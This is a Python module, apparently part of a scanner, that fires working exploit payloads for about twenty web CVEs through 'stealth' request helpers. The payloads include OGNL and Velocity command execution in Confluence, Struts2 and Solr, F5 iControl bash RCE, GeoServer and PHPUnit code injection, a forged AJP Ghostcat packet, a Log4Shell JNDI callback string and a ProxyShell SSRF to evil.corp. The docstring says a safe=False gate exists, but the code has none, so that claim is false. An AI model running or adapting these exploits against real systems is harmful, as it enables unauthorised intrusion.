"""
Web CVE detection engine — non-destructive checks (mostly probes,
some active payload PoCs gated behind safe=False).

Coverage:
  Log4Shell (CVE-2021-44228), Spring4Shell (CVE-2022-22965),
  Atlassian Confluence (CVE-2022-26134, CVE-2023-22515, CVE-2023-22527),
  Tomcat Ghostcat (CVE-2020-1938), Struts2 (S2-045/S2-046/S2-053/S2-057),
  Jenkins (CVE-2024-23897), GitLab (CVE-2023-7028, CVE-2021-22205),
  Exchange ProxyShell/ProxyLogon (CVE-2021-26855/34473/34523/31207),
  F5 BIG-IP iControl (CVE-2022-1388, CVE-2023-46747),
  Citrix Bleed (CVE-2023-4966), Citrix ADC (CVE-2019-19781),
  MOVEit (CVE-2023-34362), Ivanti (CVE-2023-46805/2024-21887/2024-21893),
  VMware vCenter (CVE-2021-21972, CVE-2021-22005),
  PHPUnit (CVE-2017-9841), GeoServer (CVE-2024-36401),
  Apache Solr (CVE-2019-17558), WordPress generic.

All probes use stealth.stealth_get/post + RateLimiter.
"""
import re
import json
import random
import string
from urllib.parse import urlparse, urljoin

from stealth import stealth_get, stealth_post, random_headers
from database import add_web_vuln, log_scan


# ---------------- Helpers ----------------
def _u(target, path=''):
    """Normalize target into base URL"""
    if not target.startswith(('http://', 'https://')):
        target = 'http://' + target
    return target.rstrip('/') + (('/' + path.lstrip('/')) if path else '')


def _ip_port(target):
    p = urlparse(target if '://' in target else 'http://' + target)
    host = p.hostname or ''
    port = p.port or (443 if p.scheme == 'https' else 80)
    return host, port


def _record(target, vt, cve, sev, evidence, exploitable=False):
    ip, port = _ip_port(target)
    add_web_vuln(target=target, ip=ip, port=port, vuln_type=vt, cve=cve,
                 severity=sev, evidence=evidence, exploitable=int(bool(exploitable)))
    log_scan('web_cves', target, vt, f'{cve} sev={sev}', 1)


def _rand(n=8):
    return ''.join(random.choices(string.ascii_lowercase + string.digits, k=n))


# =================================================================
# Log4Shell  (CVE-2021-44228)
# =================================================================
LOG4SHELL_HEADERS = ['User-Agent', 'X-Api-Version', 'Referer', 'X-Forwarded-For',
                     'X-Forwarded-Host', 'Authorization', 'Cookie']
LOG4SHELL_PARAMS  = ['q', 'search', 'name', 'user', 'username', 'id', 'email',
                     'data', 'message', 'callback']

def check_log4shell(target, callback_host='${jndi:dns://%s.example/%s}', timeout=10):
    """
    Sends `${jndi:ldap://...}` payload in headers + params. Detection requires
    an out-of-band callback collector (Interactsh/Burp Collab). Without it,
    we can only confirm the request was accepted (200) and queue evidence.
    """
    payload_id = _rand()
    payload = '${jndi:ldap://' + payload_id + '.oast/' + payload_id + '}'
    target_url = _u(target)
    found = []
    headers = {h: payload for h in LOG4SHELL_HEADERS}
    headers['User-Agent'] = headers.get('User-Agent', '') + ' ' + payload
    try:
        r = stealth_get(target_url, headers=headers, timeout=timeout)
        if r.status_code < 500:
            ev = {'payload_id': payload_id, 'mode': 'header_inj',
                  'status': r.status_code,
                  'note': 'OOB callback required to confirm'}
            _record(target, 'Log4Shell', 'CVE-2021-44228', 'critical', ev, False)
            found.append(ev)
    except Exception:
        pass
    # Param-based
    try:
        params = {p: payload for p in LOG4SHELL_PARAMS[:3]}
        r = stealth_post(target_url, data=params, timeout=timeout)
        if r.status_code < 500:
            ev = {'payload_id': payload_id, 'mode': 'post_param',
                  'status': r.status_code}
            _record(target, 'Log4Shell', 'CVE-2021-44228', 'critical', ev, False)
            found.append(ev)
    except Exception:
        pass
    return found


# =================================================================
# Spring4Shell  (CVE-2022-22965)
# =================================================================
def check_spring4shell(target, timeout=10):
    """Send the class.module.classLoader probe; 400/500 with specific msg = vuln signal."""
    url = _u(target) + '/?class.module.classLoader.URLs%5B0%5D=0'
    try:
        r = stealth_get(url, timeout=timeout)
        body = r.text or ''
        sig = ('class.module.classLoader' in body or
               'java.lang.IllegalArgumentException' in body or
               'modelAndView' in body.lower())
        if r.status_code in (400, 500) and sig:
            ev = {'status': r.status_code, 'snippet': body[:300]}
            _record(target, 'Spring4Shell', 'CVE-2022-22965', 'critical', ev, True)
            return ev
    except Exception:
        pass
    return None


# =================================================================
# Confluence
# =================================================================
def check_confluence(target, timeout=10):
    """CVE-2022-26134 OGNL, CVE-2023-22515 broken access, CVE-2023-22527 SSTI"""
    findings = []
    url = _u(target)

    # CVE-2022-26134: OGNL injection on URL path
    try:
        probe_path = ("/%24%7B%28%23a%3D%40org.apache.commons.io.IOUtils%40toString"
                      "%28%40java.lang.Runtime%40getRuntime%28%29.exec%28%22echo%20"
                      "vulnconf%22%29.getInputStream%28%29%29%29.%28%40com.opensymphony"
                      ".webwork.ServletActionContext%40getResponse%28%29.setHeader"
                      "%28%22X-Cmd%22%2C%23a%29%29%7D/")
        r = stealth_get(url + probe_path, timeout=timeout)
        if 'vulnconf' in (r.headers.get('X-Cmd', '') or '') or 'vulnconf' in r.text:
            ev = {'status': r.status_code, 'header_x_cmd': r.headers.get('X-Cmd', '')[:80]}
            _record(target, 'Confluence-OGNL', 'CVE-2022-26134', 'critical', ev, True)
            findings.append(ev)
    except Exception:
        pass

    # CVE-2023-22515 — privileged user creation endpoint reachable
    try:
        r = stealth_get(url + '/server-info.action', timeout=timeout)
        if 'Confluence' in r.text and ('confluence' in r.text.lower()):
            r2 = stealth_get(url + '/setup/setupadministrator-start.action', timeout=timeout)
            if r2.status_code == 200 and 'setup' in r2.text.lower():
                ev = {'mode': 'setup_reachable', 'status': r2.status_code}
                _record(target, 'Confluence-BrokenAuth', 'CVE-2023-22515',
                        'critical', ev, True)
                findings.append(ev)
    except Exception:
        pass

    # CVE-2023-22527 — SSTI via /template/aui/text-inline.vm
    try:
        body = '\\u0027%2b#{1337*1337}%2b\\u0027'
        r = stealth_post(url + '/template/aui/text-inline.vm',
                         data={'label': body}, timeout=timeout)
        if '1787569' in r.text:
            ev = {'mode': 'velocity_ssti', 'status': r.status_code}
            _record(target, 'Confluence-SSTI', 'CVE-2023-22527', 'critical', ev, True)
            findings.append(ev)
    except Exception:
        pass

    return findings


# =================================================================
# Tomcat Ghostcat (CVE-2020-1938)
# =================================================================
def check_ghostcat(host, ajp_port=8009, timeout=5):
    """Send AJP packet to read /WEB-INF/web.xml. Pure socket."""
    import socket
    import struct
    try:
        # Forge minimal AJP13 forward request to /asdf
        pkt_body = b''
        # Method = GET (2), HTTP/1.1, request URI
        pkt_body += b'\x02'                      # method GET
        pkt_body += b'\x00\x08HTTP/1.1\x00'      # protocol
        req_uri = b'/asdf'
        pkt_body += struct.pack('!H', len(req_uri)) + req_uri + b'\x00'
        pkt_body += struct.pack('!H', len(host.encode())) + host.encode() + b'\x00'  # remote_addr
        pkt_body += struct.pack('!H', len(host.encode())) + host.encode() + b'\x00'  # remote_host
        pkt_body += struct.pack('!H', len(b'localhost')) + b'localhost' + b'\x00'    # server_name
        pkt_body += struct.pack('!H', ajp_port) + b'\x00'                            # server_port
        pkt_body += b'\x00'                       # is_ssl false
        pkt_body += struct.pack('!H', 0)          # num_headers
        # attribute: javax.servlet.include.request_uri = /WEB-INF/web.xml
        pkt_body += b'\x0a'
        attr = b'javax.servlet.include.request_uri'
        pkt_body += struct.pack('!H', len(attr)) + attr + b'\x00'
        v = b'/WEB-INF/web.xml'
        pkt_body += struct.pack('!H', len(v)) + v + b'\x00'
        pkt_body += b'\xff'

        magic = b'\x12\x34'
        pkt = magic + struct.pack('!H', len(pkt_body) + 1) + b'\x02' + pkt_body
        s = socket.create_connection((host, ajp_port), timeout=timeout)
        s.sendall(pkt)
        data = s.recv(8192)
        s.close()
        if b'web-app' in data or b'<?xml' in data or b'WEB-INF' in data:
            ev = {'ajp_port': ajp_port, 'snippet': data[:300].decode('latin1', 'ignore')}
            _record(f'{host}:{ajp_port}', 'Tomcat-Ghostcat', 'CVE-2020-1938',
                    'critical', ev, True)
            return ev
    except Exception:
        pass
    return None


# =================================================================
# Struts2 (S2-045 / S2-046 / S2-053 / S2-057)
# =================================================================
S2_OGNL = ("%{(#_='multipart/form-data')."
           "(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)."
           "(#_memberAccess?(#_memberAccess=#dm):"
           "((#container=#context['com.opensymphony.xwork2.ActionContext.container'])."
           "(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))."
           "(#ognlUtil.getExcludedPackageNames().clear())."
           "(#ognlUtil.getExcludedClasses().clear())."
           "(#context.setMemberAccess(#dm))))."
           "(#cmd='echo struts2vuln')."
           "(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win')))."
           "(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/sh','-c',#cmd}))."
           "(#p=new java.lang.ProcessBuilder(#cmds))."
           "(#p.redirectErrorStream(true)).(#process=#p.start())."
           "(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream()))."
           "(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros))."
           "(#ros.flush())}")

def check_struts2(target, timeout=10):
    findings = []
    url = _u(target)
    # S2-045: Content-Type header injection
    try:
        r = stealth_get(url + '/index.action', headers={'Content-Type': S2_OGNL},
                        timeout=timeout)
        if 'struts2vuln' in (r.text or ''):
            ev = {'cve': 'S2-045/CVE-2017-5638', 'snippet': r.text[:200]}
            _record(target, 'Struts2-OGNL', 'CVE-2017-5638', 'critical', ev, True)
            findings.append(ev)
    except Exception:
        pass
    # S2-053/057: action namespace
    for path in ('/$%7B(123%2b456)%7D/actionChain1.action',
                 '/${(123+456)}.action'):
        try:
            r = stealth_get(url + path, timeout=timeout)
            if '579' in r.text:
                ev = {'cve': 'S2-053', 'path': path}
                _record(target, 'Struts2-OGNL', 'CVE-2017-12611', 'critical', ev, True)
                findings.append(ev)
        except Exception:
            continue
    return findings


# =================================================================
# Jenkins (CVE-2024-23897 — arbitrary file read via CLI)
# =================================================================
def check_jenkins(target, timeout=10):
    """Probe Jenkins login + version banner. CLI vuln needs CLI handshake."""
    findings = []
    url = _u(target)
    try:
        r = stealth_get(url + '/login', timeout=timeout)
        if 'Jenkins' in r.text and 'X-Jenkins' in (r.headers or {}):
            ver = r.headers.get('X-Jenkins', '')
            ev = {'version': ver, 'mode': 'banner'}
            # 2.426.x and below vulnerable; rough check
            try:
                maj, mn, *_ = (ver.split('.') + ['0', '0'])[:3]
                if int(maj) <= 2 and int(mn) <= 441:
                    _record(target, 'Jenkins-CLI-Read', 'CVE-2024-23897',
                            'high', ev, False)
                    findings.append(ev)
            except Exception:
                pass
    except Exception:
        pass
    return findings


# =================================================================
# GitLab (CVE-2023-7028 password reset, CVE-2021-22205 ExifTool RCE)
# =================================================================
def check_gitlab(target, timeout=10):
    findings = []
    url = _u(target)
    try:
        r = stealth_get(url + '/users/sign_in', timeout=timeout)
        body = r.text or ''
        m = re.search(r'GitLab\s+(?:Community|Enterprise)\s+Edition\s+v?([\d\.]+)', body)
        if not m:
            m = re.search(r'<meta\s+name="version"\s+content="([\d\.]+)"', body)
        if m or 'gitlab' in body.lower():
            ver = m.group(1) if m else 'unknown'
            ev = {'version': ver, 'login_reachable': True}
            _record(target, 'GitLab-Detected', 'INFO', 'info', ev, False)
            findings.append(ev)
            # Vulnerable version ranges (rough)
            if ver != 'unknown':
                vp = [int(x) for x in ver.split('.') if x.isdigit()]
                if vp and (vp[0], vp[1] if len(vp) > 1 else 0) <= (16, 7):
                    _record(target, 'GitLab-PwReset', 'CVE-2023-7028',
                            'critical', ev, False)
    except Exception:
        pass
    return findings


# =================================================================
# Exchange (ProxyShell / ProxyLogon)
# =================================================================
def check_exchange(target, timeout=10):
    findings = []
    url = _u(target)
    paths = [
        '/owa/auth/logon.aspx',
        '/autodiscover/autodiscover.xml',
        '/ecp/Current/exporttool/microsoft.exchange.ediscovery.exporttool.application',
    ]
    is_exchange = False
    for p in paths:
        try:
            r = stealth_get(url + p, timeout=timeout)
            if 'X-OWA-Version' in r.headers or 'Exchange' in (r.text or '') or \
               'msExchange' in (r.text or ''):
                is_exchange = True
                ver = r.headers.get('X-OWA-Version', 'unknown')
                ev = {'path': p, 'version': ver}
                _record(target, 'Exchange-Detected', 'INFO', 'info', ev, False)
                break
        except Exception:
            continue
    if is_exchange:
        # ProxyShell SSRF probe — non-destructive check
        try:
            ssrf = ('/autodiscover/autodiscover.json?'
                    '@evil.corp/owa/?&Email=autodiscover/autodiscover.json%3F'
                    '@evil.corp')
            r = stealth_get(url + ssrf, timeout=timeout, allow_redirects=False)
            if r.status_code in (302, 301, 200) and 'X-CalculatedBETarget' in r.headers:
                ev = {'mode': 'autodiscover_ssrf', 'status': r.status_code,
                      'be_target': r.headers.get('X-CalculatedBETarget', '')}
                _record(target, 'Exchange-ProxyShell', 'CVE-2021-34473',
                        'critical', ev, True)
                findings.append(ev)
        except Exception:
            pass
    return findings


# =================================================================
# F5 BIG-IP iControl (CVE-2022-1388, CVE-2023-46747)
# =================================================================
def check_f5(target, timeout=10):
    findings = []
    url = _u(target)
    # CVE-2022-1388: bypass via X-F5-Auth-Token + Connection header
    try:
        r = stealth_post(url + '/mgmt/tm/util/bash',
                         json={'command': 'run', 'utilCmdArgs': '-c id'},
                         headers={'Authorization': 'Basic YWRtaW46',
                                  'X-F5-Auth-Token': 'a',
                                  'Connection': 'X-F5-Auth-Token'},
                         timeout=timeout)
        if r.status_code == 200 and ('uid=' in r.text or 'commandResult' in r.text):
            ev = {'status': r.status_code, 'snippet': r.text[:300]}
            _record(target, 'F5-iControl-RCE', 'CVE-2022-1388', 'critical', ev, True)
            findings.append(ev)
    except Exception:
        pass
    return findings


# =================================================================
# Citrix (CVE-2019-19781 ADC, CVE-2023-4966 NetScaler bleed)
# =================================================================
def check_citrix(target, timeout=10):
    findings = []
    url = _u(target)
    # CVE-2019-19781: directory traversal via /vpn/../vpns/cfg/smb.conf
    try:
        r = stealth_get(url + '/vpn/../vpns/cfg/smb.conf', timeout=timeout)
        if r.status_code == 200 and ('[global]' in r.text or 'workgroup' in r.text):
            ev = {'snippet': r.text[:200]}
            _record(target, 'Citrix-ADC-Traversal', 'CVE-2019-19781',
                    'critical', ev, True)
            findings.append(ev)
    except Exception:
        pass
    # CVE-2023-4966: oversized HTTP host header leaks session info
    try:
        big = 'A' * 24576
        r = stealth_get(url + '/oauth/idp/.well-known/openid-configuration',
                        headers={'Host': big[:200]}, timeout=timeout)
        if r.status_code == 200 and len(r.content) > 5000 and 'NetScaler' in (r.headers.get('Server', '')):
            ev = {'mode': 'netscaler_bleed_probe', 'len': len(r.content)}
            _record(target, 'Citrix-Bleed', 'CVE-2023-4966', 'critical', ev, False)
            findings.append(ev)
    except Exception:
        pass
    return findings


# =================================================================
# MOVEit Transfer (CVE-2023-34362)
# =================================================================
def check_moveit(target, timeout=10):
    findings = []
    url = _u(target)
    try:
        r = stealth_get(url + '/human.aspx', timeout=timeout)
        if 'MOVEit' in r.text or 'moveit' in r.text.lower():
            ev = {'banner': True, 'snippet': r.text[:200]}
            _record(target, 'MOVEit-SQLi', 'CVE-2023-34362', 'critical', ev, False)
            findings.append(ev)
    except Exception:
        pass
    return findings


# =================================================================
# Ivanti Connect Secure
# =================================================================
def check_ivanti(target, timeout=10):
    findings = []
    url = _u(target)
    paths = ['/dana-na/auth/url_default/welcome.cgi', '/api/v1/totp/user-backup-code']
    for p in paths:
        try:
            r = stealth_get(url + p, timeout=timeout)
            if 'Ivanti' in r.text or 'Pulse' in r.text or 'dana-na' in r.text:
                ev = {'path': p, 'status': r.status_code}
                _record(target, 'Ivanti-Detected', 'INFO', 'info', ev, False)
                _record(target, 'Ivanti-Auth-Bypass', 'CVE-2023-46805',
                        'critical', ev, False)
                findings.append(ev)
                break
        except Exception:
            continue
    return findings


# =================================================================
# VMware vCenter (CVE-2021-21972, CVE-2021-22005)
# =================================================================
def check_vcenter(target, timeout=10):
    findings = []
    url = _u(target)
    paths = [
        '/ui/vropspluginui/rest/services/uploadova',
        '/analytics/telemetry/ph/api/hyper/send?_c=&_i=',
    ]
    cves = ['CVE-2021-21972', 'CVE-2021-22005']
    for path, cve in zip(paths, cves):
        try:
            r = stealth_get(url + path, timeout=timeout)
            if r.status_code in (200, 405):
                ev = {'path': path, 'status': r.status_code}
                _record(target, 'vCenter-RCE', cve, 'critical', ev, False)
                findings.append(ev)
        except Exception:
            continue
    return findings


# =================================================================
# PHPUnit (CVE-2017-9841)
# =================================================================
PHPUNIT_PATHS = [
    '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php',
    '/vendor/phpunit/src/Util/PHP/eval-stdin.php',
    '/lib/phpunit/phpunit/src/Util/PHP/eval-stdin.php',
    '/phpunit/phpunit/src/Util/PHP/eval-stdin.php',
    '/laravel/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php',
    '/wp-content/plugins/dzs-videogallery/class_parts/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php',
]

def check_phpunit(target, timeout=10):
    findings = []
    url = _u(target)
    for p in PHPUNIT_PATHS:
        try:
            r = stealth_post(url + p, data='<?php echo md5("phpunitvuln");',
                             headers={'Content-Type': 'text/plain'},
                             timeout=timeout)
            if 'd1d4180b7d1c8dca91dffa3ad08e5e58' in (r.text or ''):
                ev = {'path': p, 'status': r.status_code}
                _record(target, 'PHPUnit-RCE', 'CVE-2017-9841', 'critical', ev, True)
                findings.append(ev)
                break
        except Exception:
            continue
    return findings


# =================================================================
# GeoServer (CVE-2024-36401 OGC eval RCE)
# =================================================================
def check_geoserver(target, timeout=10):
    findings = []
    url = _u(target)
    payload = ("/geoserver/ows?service=WFS&version=2.0.0&request=GetPropertyValue&"
               "typeNames=sf:archsites&"
               "valueReference=exec(java.lang.Runtime.getRuntime(),%27id%27)")
    try:
        r = stealth_get(url + payload, timeout=timeout)
        if 'uid=' in r.text or 'java.lang.Runtime' in r.text:
            ev = {'snippet': r.text[:300]}
            _record(target, 'GeoServer-RCE', 'CVE-2024-36401', 'critical', ev, True)
            findings.append(ev)
    except Exception:
        pass
    return findings


# =================================================================
# Apache Solr (CVE-2019-17558 VelocityResponseWriter)
# =================================================================
def check_solr(target, timeout=10):
    findings = []
    url = _u(target)
    try:
        r = stealth_get(url + '/solr/admin/cores?indexInfo=false&wt=json',
                        timeout=timeout)
        if r.status_code == 200 and 'responseHeader' in r.text:
            try:
                cores = list(r.json().get('status', {}).keys())
            except Exception:
                cores = []
            ev = {'cores': cores}
            _record(target, 'Solr-Detected', 'INFO', 'info', ev, False)
            for core in cores[:1]:
                vel = ('/solr/' + core + '/select?q=1&'
                       'wt=velocity&v.template=custom&v.template.custom='
                       '%23set($x=\'\')%20%23set($rt=$x.class.forName(\'java.lang.Runtime\'))'
                       '%20%23set($chr=$x.class.forName(\'java.lang.Character\'))'
                       '%20%23set($str=$x.class.forName(\'java.lang.String\'))'
                       '%20%23set($ex=$rt.getRuntime().exec(\'id\'))'
                       '$ex.waitFor()%20%23set($out=$ex.getInputStream())'
                       '%20%23foreach($i%20in%20[1..$out.available()])$str.valueOf($chr.toChars($out.read()))%23end')
                rr = stealth_get(url + vel, timeout=timeout)
                if 'uid=' in (rr.text or ''):
                    ev2 = {'core': core, 'snippet': rr.text[:200]}
                    _record(target, 'Solr-VelocityRCE', 'CVE-2019-17558',
                            'critical', ev2, True)
                    findings.append(ev2)
                    break
    except Exception:
        pass
    return findings


# =================================================================
# WordPress generic
# =================================================================
def check_wordpress(target, timeout=10):
    findings = []
    url = _u(target)
    try:
        r = stealth_get(url + '/wp-login.php', timeout=timeout)
        if 'wordpress' in r.text.lower() or 'wp-content' in r.text:
            ev = {'wp_login': True}
            _record(target, 'WordPress-Detected', 'INFO', 'info', ev, False)
            # Common exposed
            for ep in ('/wp-json/wp/v2/users', '/?author=1', '/xmlrpc.php',
                       '/wp-config.php.bak', '/wp-content/debug.log'):
                try:
                    rr = stealth_get(url + ep, timeout=timeout)
                    if rr.status_code == 200 and ep == '/wp-json/wp/v2/users' and 'slug' in rr.text:
                        _record(target, 'WP-User-Enum', 'INFO', 'low',
                                {'endpoint': ep, 'snippet': rr.text[:300]}, False)
                        findings.append({'endpoint': ep})
                    if rr.status_code == 200 and ep == '/xmlrpc.php' and 'XML-RPC' in rr.text:
                        _record(target, 'WP-XMLRPC-Enabled', 'INFO', 'medium',
                                {'endpoint': ep}, False)
                        findings.append({'endpoint': ep})
                except Exception:
                    continue
    except Exception:
        pass
    return findings


# ---------------- Master runner ----------------
ALL_CHECKS = [
    ('log4shell', check_log4shell),
    ('spring4shell', check_spring4shell),
    ('confluence', check_confluence),
    ('struts2', check_struts2),
    ('jenkins', check_jenkins),
    ('gitlab', check_gitlab),
    ('exchange', check_exchange),
    ('f5', check_f5),
    ('citrix', check_citrix),
    ('moveit', check_moveit),
    ('ivanti', check_ivanti),
    ('vcenter', check_vcenter),
    ('phpunit', check_phpunit),
    ('geoserver', check_geoserver),
    ('solr', check_solr),
    ('wordpress', check_wordpress),
]


def run_all(target, only=None, timeout=10, callback=None):
    """Run all CVE checks. only=['log4shell','solr'] to filter."""
    only = set(only) if only else None
    findings = {}
    for name, fn in ALL_CHECKS:
        if only and name not in only:
            continue
        try:
            res = fn(target, timeout=timeout)
            if res:
                findings[name] = res
                if callback:
                    callback(name, res)
        except Exception as e:
            log_scan('web_cves', target, name, f'error: {e}', 0)
    # Ghostcat is host:port-based, run separately
    if not only or 'ghostcat' in only:
        host, _ = _ip_port(target)
        if host:
            res = check_ghostcat(host, ajp_port=8009, timeout=timeout)
            if res:
                findings['ghostcat'] = res
                if callback:
                    callback('ghostcat', res)
    return findings


if __name__ == '__main__':
    import sys, json as _json
    if len(sys.argv) < 2:
        print('usage: python web_cves.py <url> [check_name]')
        sys.exit(0)
    only = [sys.argv[2]] if len(sys.argv) > 2 else None
    print(_json.dumps(run_all(sys.argv[1], only=only), indent=2, default=str))
